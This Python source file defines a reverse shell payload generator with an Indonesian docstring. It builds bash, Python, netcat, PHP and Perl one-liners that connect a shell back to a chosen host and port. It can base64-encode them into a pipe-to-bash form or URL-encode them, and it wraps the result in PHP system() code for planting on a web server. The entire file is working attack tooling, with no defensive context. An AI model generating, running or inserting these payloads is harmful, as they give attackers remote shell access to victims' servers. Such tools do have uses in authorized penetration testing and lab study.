"""
Reverse Shell Generator - Generate berbagai tipe reverse shell payload
"""

import base64
import urllib.parse

class ReverseShellGenerator:
    def __init__(self, lhost, lport):
        self.lhost = lhost
        self.lport = lport
    
    def generate_bash_shell(self):
        """Generate Bash reverse shell."""
        payload = f"bash -c 'bash -i >& /dev/tcp/{self.lhost}/{self.lport} 0>&1'"
        return payload
    
    def generate_python_shell(self):
        """Generate Python reverse shell."""
        payload = f"python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{self.lhost}\",{self.lport}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/bash\",\"-i\"])'"
        return payload
    
    def generate_netcat_shell(self):
        """Generate Netcat reverse shell."""
        payload = f"nc -e /bin/bash {self.lhost} {self.lport}"
        return payload
    
    def generate_php_exec_shell(self):
        """Generate PHP exec reverse shell."""
        payload = f"php -r '$sock=fsockopen(\"{self.lhost}\",{self.lport});exec(\"/bin/bash -i <&3 >&3 2>&3\");'"
        return payload
    
    def generate_perl_shell(self):
        """Generate Perl reverse shell."""
        payload = f"perl -e 'use Socket;$i=\"{self.lhost}\";$p={self.lport};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/bash -i\");}};'"
        return payload
    
    def encode_base64(self, payload):
        """Encode payload with base64."""
        encoded = base64.b64encode(payload.encode()).decode()
        return f"echo {encoded}|base64 -d|bash"
    
    def encode_url(self, payload):
        """URL encode payload."""
        return urllib.parse.quote(payload)
    
    def generate_php_wrapper(self, command, encoding='plain'):
        """Wrap shell command in PHP code."""
        if encoding == 'base64':
            command = self.encode_base64(command)
        elif encoding == 'url':
            command = self.encode_url(command)
        
        php_code = f"<?php system('{command}'); ?>"
        return php_code.encode('utf-8')
    
    def generate(self, shell_type='bash', encoding='plain'):
        """
        Generate reverse shell payload.
        
        shell_type: 'bash', 'python', 'netcat', 'php', 'perl'
        encoding: 'plain', 'base64', 'url'
        """
        # Generate base command
        if shell_type == 'bash':
            command = self.generate_bash_shell()
        elif shell_type == 'python':
            command = self.generate_python_shell()
        elif shell_type == 'netcat':
            command = self.generate_netcat_shell()
        elif shell_type == 'php':
            command = self.generate_php_exec_shell()
        elif shell_type == 'perl':
            command = self.generate_perl_shell()
        else:
            command = self.generate_bash_shell()
        
        # Wrap in PHP
        payload = self.generate_php_wrapper(command, encoding)
        
        return payload

if __name__ == "__main__":
    # Test
    gen = ReverseShellGenerator("10.10.10.10", 4444)
    
    print("=== Bash Shell ===")
    print(gen.generate('bash', 'plain'))
    
    print("\n=== Base64 Encoded ===")
    print(gen.generate('bash', 'base64'))
